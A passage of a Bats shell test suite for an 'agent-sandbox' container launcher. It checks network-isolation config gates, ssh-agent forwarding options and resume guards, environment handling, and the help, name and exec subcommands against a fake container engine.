  [ "$status" -eq 0 ]
  grep -q -- '-p 127.0.0.1:3000:3000' "$FAKE_ENGINE_LOG"
}

@test "the gate reads the merged config, not just the shared file" {
  # A plausible implementation that only inspects config.toml passes every test
  # above and fails this one.
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "pasta"
EOF
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[network]
mode = "host"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"network isolation"* ]]
}

@test "the gate blames the directory, not the file that did not set the key" {
  # The gate reads the merged config, so a local override is what set this. Naming
  # config.toml would send the reader to review an innocent committed file.
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "x:latest"
EOF
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[network]
mode = "host"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" != *"config.toml sets network.mode"* ]]
}

# A project can trip both gates at once, and each flag re-arms the other gate, so
# a message naming only its own flag is a loop: --new -> "use --build" -> --build
# -> "use --new" -> forever. Every message names every flag still outstanding.

@test "a config gate plus an unapproved Containerfile names both flags" {
  printf 'FROM agent-sandbox-base:latest\nUSER agent\n' \
    >"$PROJECT/.agent-sandbox/Containerfile"
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "host"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"agent-sandbox --new --build"* ]]
}

@test "--new on a project that also needs a build still names both flags" {
  # The gate the user just cleared is skipped; the other one must not send them
  # back to a bare --build, which would re-arm the first.
  printf 'FROM agent-sandbox-base:latest\nUSER agent\n' \
    >"$PROJECT/.agent-sandbox/Containerfile"
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "host"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" --new -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"agent-sandbox --new --build"* ]]
}

@test "--new --build clears both gates and launches" {
  printf 'FROM agent-sandbox-base:latest\nUSER agent\n' \
    >"$PROJECT/.agent-sandbox/Containerfile"
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "host"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" --new --build -- true
  [ "$status" -eq 0 ]
  grep -q -- '--network host' "$FAKE_ENGINE_LOG"
}

@test "an unapproved Containerfile alone names only --build" {
  # The config is inert, so --new is not outstanding and must not be suggested.
  printf 'FROM agent-sandbox-base:latest\nUSER agent\n' \
    >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"agent-sandbox --build"* ]]
  [[ "$output" != *"--new --build"* ]]
}

@test "moving a gated key between the two files is drift" {
  # The fingerprint concatenates both files; without a boundary between them the
  # shared and split layouts hash identically.
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "x:latest"
[resources]
memory = "8g"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" --new -- true
  [ "$status" -eq 0 ]

  # Same merged config, different halves.
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "x:latest"
EOF
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[resources]
memory = "8g"
EOF
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" == *"config changed since sandbox created"* ]]
}

@test "AGENT_SANDBOX_NETWORK is never gated" {
  # An env var is the user typing it now, not a file that may not be theirs.
  cd "$PROJECT"
  AGENT_SANDBOX_NETWORK=host run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--network host' "$FAKE_ENGINE_LOG"
}

@test "[env] values become -e arguments" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[env]
GOPRIVATE = "github.com/acme/*"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -qF -- '-e GOPRIVATE=github.com/acme/*' "$FAKE_ENGINE_LOG"
}

@test "[env] is applied before --env-file so env_file wins" {
  printf 'X=fromfile\n' >"$PROJECT/.agent-sandbox/env"
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[env]
GOPRIVATE = "github.com/acme/*"
EOF
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
env_file = ".agent-sandbox/env"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  runline="$(grep '^run ' "$FAKE_ENGINE_LOG")"
  # The engine takes the last value, so [env] must precede --env-file on argv.
  [[ "$runline" == *"-e GOPRIVATE="*"--env-file"* ]]
}

@test "a project without [env] gets only the launcher's own -e HOME" {
  : >"$PROJECT/.agent-sandbox/config.toml"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  runline="$(grep '^run ' "$FAKE_ENGINE_LOG")"
  [[ "$runline" == *"-e HOME=/home/agent"* ]]
  [ "$(printf '%s\n' "$runline" | grep -o -- '-e ' | wc -l)" -eq 1 ]
}

# --- ssh-agent forwarding ---

@test "the ssh agent socket is mounted and SSH_AUTH_SOCK set when forwarding is asked for" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -qF -- "-v $SSH_AUTH_SOCK:/run/ssh-agent.sock " "$FAKE_ENGINE_LOG"
  grep -qF -- '-e SSH_AUTH_SOCK=/run/ssh-agent.sock' "$FAKE_ENGINE_LOG"
}

@test "the ssh agent socket mount never relabels the host socket" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  refute_log "$SSH_AUTH_SOCK:/run/ssh-agent.sock:z"
  refute_log "$SSH_AUTH_SOCK:/run/ssh-agent.sock:Z"
}

@test "host known_hosts is mounted read-only as an additional trusted source" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h/.ssh"
  printf 'github.com ssh-ed25519 AAAA...\n' >"$h/.ssh/known_hosts"
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  # Mounted read-only at a *separate* path, and named as GlobalKnownHostsFile.
  grep -qF -- "-v $h/.ssh/known_hosts:/home/agent/.ssh/known_hosts.host:ro,z" "$FAKE_ENGINE_LOG"
  grep -qF -- 'GlobalKnownHostsFile=/home/agent/.ssh/known_hosts.host' "$FAKE_ENGINE_LOG"
  # accept-new still applies, writing to the writable per-sandbox file — so a
  # known_hosts that lacks the target host cannot wedge the fetch.
  grep -qF -- 'StrictHostKeyChecking=accept-new' "$FAKE_ENGINE_LOG"
  grep -qF -- 'UserKnownHostsFile=/home/agent/.ssh/known_hosts' "$FAKE_ENGINE_LOG"
}

@test "with no host known_hosts, ssh trusts on first use into a writable file" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"   # no .ssh/known_hosts
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -qF -- 'StrictHostKeyChecking=accept-new' "$FAKE_ENGINE_LOG"
  grep -qF -- 'UserKnownHostsFile=/home/agent/.ssh/known_hosts' "$FAKE_ENGINE_LOG"
  # No global file, and nothing mounted, when the host has none.
  refute_log 'GlobalKnownHostsFile'
  refute_log ':ro,z'
}

@test "a user's own [env] GIT_SSH_COMMAND is not overridden by the forward" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h/.ssh"
  printf 'github.com ssh-ed25519 AAAA...\n' >"$h/.ssh/known_hosts"
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[env]
GIT_SSH_COMMAND = "ssh -o ProxyCommand=corkscrew"
EOF
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  # The user's command stands; the forward adds no second GIT_SSH_COMMAND and does
  # not layer its own known-hosts flags on top.
  grep -qF -- '-e GIT_SSH_COMMAND=ssh -o ProxyCommand=corkscrew' "$FAKE_ENGINE_LOG"
  refute_log 'accept-new'
  refute_log 'GlobalKnownHostsFile'
}

@test "AGENT_SANDBOX_FORWARD_SSH with a non 0/1 value is a hard error" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[ssh]
forward = true
EOF
  cd "$PROJECT"
  # A truthy-looking value must not silently disable forwarding and mask the config.
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=true run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"must be 0 or 1"* ]]
  ! grep -q '^run ' "$FAKE_ENGINE_LOG"
}

@test "no ssh agent is forwarded by default" {
  make_ssh_agent_socket   # a socket exists, but nobody asked
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  refute_log 'ssh-agent.sock'
  refute_log 'SSH_AUTH_SOCK'
}

@test "a config.local.toml [ssh] forward turns forwarding on" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[ssh]
forward = true
EOF
  cd "$PROJECT"
  HOME="$h" run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -qF -- '-e SSH_AUTH_SOCK=/run/ssh-agent.sock' "$FAKE_ENGINE_LOG"
}

@test "AGENT_SANDBOX_FORWARD_SSH=0 overrides a config forward" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[ssh]
forward = true
EOF
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=0 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  refute_log 'ssh-agent.sock'
}

@test "asking to forward ssh with no agent socket errors before creating anything" {
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" SSH_AUTH_SOCK= AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"no agent socket"* ]]
  ! grep -q '^run ' "$FAKE_ENGINE_LOG"
}

# --- ssh-forward resume guards ---

@test "resuming a plain sandbox while asking to forward ssh errors and names --new" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" run "$LAUNCHER" -- true                              # plain container
  [ "$status" -eq 0 ]
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true   # now ask for it
  [ "$status" -ne 0 ]
  [[ "$output" == *"created without it"* ]]
  [[ "$output" == *"--new"* ]]
}

@test "resuming an ssh-forward sandbox without asking errors and names --new" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true   # forward container
  [ "$status" -eq 0 ]
  HOME="$h" run "$LAUNCHER" -- true                              # plain launch
  [ "$status" -ne 0 ]
  [[ "$output" == *"created with ssh agent forwarding"* ]]
  [[ "$output" == *"--new"* ]]
}

@test "--new switches ssh forwarding without a mismatch error" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" --new -- true
  [ "$status" -eq 0 ]
  grep -qF -- '-e SSH_AUTH_SOCK=/run/ssh-agent.sock' "$FAKE_ENGINE_LOG"
}

@test "resuming a forward sandbox warns when the agent socket path has changed" {
  make_ssh_agent_socket                                   # binds socket A at create
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  # The agent restarts onto a new path; the sandbox still binds the old one.
  python3 -c 'import socket,sys; socket.socket(socket.AF_UNIX).bind(sys.argv[1])' \
    "$BATS_TEST_TMPDIR/ssh-agent-new.sock"
  HOME="$h" SSH_AUTH_SOCK="$BATS_TEST_TMPDIR/ssh-agent-new.sock" \
    AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]                                      # a warning, not a failure
  [[ "$output" == *"--new to rebind"* ]]
}

@test "resuming a forward sandbox with the same agent stays quiet" {
  make_ssh_agent_socket
  local h="$BATS_TEST_TMPDIR/home"; mkdir -p "$h"
  cd "$PROJECT"
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  HOME="$h" AGENT_SANDBOX_FORWARD_SSH=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" != *"rebind"* ]]
}
@test "--help prints usage and exits 0 without touching the engine" {
  cd "$PROJECT"
  run "$LAUNCHER" --help
  [ "$status" -eq 0 ]
  [[ "$output" == *"Usage:"* ]]
  [[ "$output" == *"agent-sandbox init"* ]]
  # Help must not create a container, and must not seed per-project state.
  [ ! -s "$FAKE_ENGINE_LOG" ]
  [ ! -e "$PROJECT/.agent-sandbox/state" ]
}

@test "-h is an alias for --help" {
  cd "$PROJECT"
  run "$LAUNCHER" -h
  [ "$status" -eq 0 ]
  [[ "$output" == *"Usage:"* ]]
}

@test "--help works even when config.toml is broken" {
  # The help scan runs before config load, so a project that cannot launch can
  # still ask how to use the tool.
  echo 'bogus_key = 1' >"$PROJECT/.agent-sandbox/config.toml"
  cd "$PROJECT"
  run "$LAUNCHER" --help
  [ "$status" -eq 0 ]
  [[ "$output" == *"Usage:"* ]]
  [[ "$output" != *"unknown key"* ]]
}

@test "a --help after -- is passed through, not treated as launcher help" {
  cd "$PROJECT"
  run "$LAUNCHER" -- echo --help
  [ "$status" -eq 0 ]
  [[ "$output" != *"attach/create the sandbox"* ]]
}

@test "init --help shows init options via init.py" {
  cd "$PROJECT"
  run "$LAUNCHER" init --help
  [ "$status" -eq 0 ]
  [[ "$output" == *"agent-sandbox init"* ]]
  [[ "$output" == *"--tools"* ]]
  [[ "$output" == *"--harness"* ]]
  # The launcher-supplied internals stay hidden.
  [[ "$output" != *"--image-tag"* ]]
}

# --- name subcommand ---

@test "name prints the container name and exits 0" {
  cd "$PROJECT"
  run "$LAUNCHER" name
  [ "$status" -eq 0 ]
  expected="agentbox-project-$(printf '%s' "$PROJECT" | sha256sum | cut -c1-12)"
  [ "$output" = "$expected" ]
}

@test "name does not touch the engine" {
  cd "$PROJECT"
  run "$LAUNCHER" name
  [ "$status" -eq 0 ]
  [ ! -s "$FAKE_ENGINE_LOG" ]
}

@test "name works with no .agent-sandbox directory" {
  rmdir "$PROJECT/.agent-sandbox"
  cd "$PROJECT"
  run "$LAUNCHER" name
  [ "$status" -eq 0 ]
  [[ "$output" == agentbox-project-* ]]
}

# --- exec subcommand ---

@test "exec runs a command non-interactively (no -it)" {
  cd "$PROJECT"
  run "$LAUNCHER" exec -- true
  [ "$status" -eq 0 ]
  # The exec should NOT have -it flags.
  exec_line=$(grep '^exec ' "$FAKE_ENGINE_LOG" || true)
  [[ "$exec_line" != *"-it"* ]]
}

@test "exec creates the container if it does not exist" {
  cd "$PROJECT"
  run "$LAUNCHER" exec -- true
  [ "$status" -eq 0 ]
  grep -q '^run ' "$FAKE_ENGINE_LOG"
}

@test "exec resumes an existing container" {
  cd "$PROJECT"
  run "$LAUNCHER" exec -- true
  [ "$status" -eq 0 ]
  : >"$FAKE_ENGINE_LOG"
  run "$LAUNCHER" exec -- true
  [ "$status" -eq 0 ]
  # No new run: the container was resumed, not recreated.
  ! grep -q '^run ' "$FAKE_ENGINE_LOG"
}

@test "exec without -- before the command fails" {
  cd "$PROJECT"
  run "$LAUNCHER" exec true
  [ "$status" -ne 0 ]
  [[ "$output" == *"requires --"* ]]
}

@test "exec without a command fails" {
  cd "$PROJECT"
  run "$LAUNCHER" exec --
  [ "$status" -ne 0 ]
  [[ "$output" == *"requires a command"* ]]
}

@test "exec propagates the command exit code" {
  cd "$PROJECT"
  run "$LAUNCHER" exec -- sh -c 'exit 42'
  [ "$status" -eq 42 ]
}

@test "exec streams stdout from the command" {
  cd "$PROJECT"
  run "$LAUNCHER" exec -- sh -c 'echo hello-from-exec'
  [ "$status" -eq 0 ]
  [[ "$output" == *"hello-from-exec"* ]]
}

@test "existing interactive behavior is unchanged (default still uses -it)" {
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  exec_line=$(grep '^exec ' "$FAKE_ENGINE_LOG" || true)
  [[ "$exec_line" == *"-it"* ]]
}

@test "existing interactive behavior is unchanged (resume still uses -it)" {
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  : >"$FAKE_ENGINE_LOG"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  exec_line=$(grep '^exec ' "$FAKE_ENGINE_LOG" || true)
  [[ "$exec_line" == *"-it"* ]]
}
